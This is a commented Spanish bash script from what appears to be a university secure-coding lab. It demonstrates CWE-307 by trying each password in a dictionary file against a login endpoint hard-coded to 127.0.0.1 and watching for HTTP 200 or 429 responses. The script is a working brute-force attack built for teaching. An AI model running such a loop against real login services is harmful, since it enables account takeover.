#!/usr/bin/env bash
# ============================================================================
#  fuerza_bruta.sh  ·  Demostracion de CWE-307 (SOLO contra 127.0.0.1)
#  Seguridad en Desarrollo de Software (DSING007) — Universidad Nueva Galicia
#  Prueba, una por una, las contrasenas de diccionario.txt contra /login.
#  Uso:  ./fuerza_bruta.sh [usuario]      (por defecto: bruno)
# ============================================================================
set -euo pipefail                      # modo estricto (ver montar_laboratorio.sh)
cd "$(dirname "$0")"                   # trabajamos junto a diccionario.txt

USUARIO="${1:-bruno}"                  # a quien atacamos; por defecto bruno
# El objetivo esta FIJO en 127.0.0.1: este script NO acepta otro destino.
URL="http://127.0.0.1:8086/login"
n=0                                    # contador de intentos
# Archivo temporal para guardar cada respuesta; 'trap' lo borra al terminar.
TMP=$(mktemp); trap 'rm -f "$TMP"' EXIT

# Leemos diccionario.txt linea por linea; cada linea es una contrasena.
while IFS= read -r clave; do
  n=$((n+1))                           # un intento mas
  # curl manda el POST con el JSON. -o guarda el cuerpo de la respuesta en el
  # temporal; -w '%{http_code}' imprime SOLO el codigo HTTP (200, 401, 429...).
  codigo=$(curl -s -o "$TMP" -w '%{http_code}' -X POST "$URL" \
    -H 'Content-Type: application/json' \
    -d "{\"usuario\":\"$USUARIO\",\"contrasena\":\"$clave\"}")
  printf '%2d  %-14s -> %s\n' "$n" "$clave" "$codigo"   # una linea por intento
  if [[ "$codigo" == "200" ]]; then    # 200 = el servidor nos dio un pase
    echo ">> CONTRASENA ENCONTRADA para '$USUARIO': $clave  (intento $n)"
    exit 0
  fi
  if [[ "$codigo" == "429" ]]; then    # 429 = el servidor nos freno
    echo ">> El servidor limito los intentos (429). Retry-After indica cuanto esperar."
    exit 1
  fi
done < diccionario.txt
echo ">> Diccionario agotado sin exito."
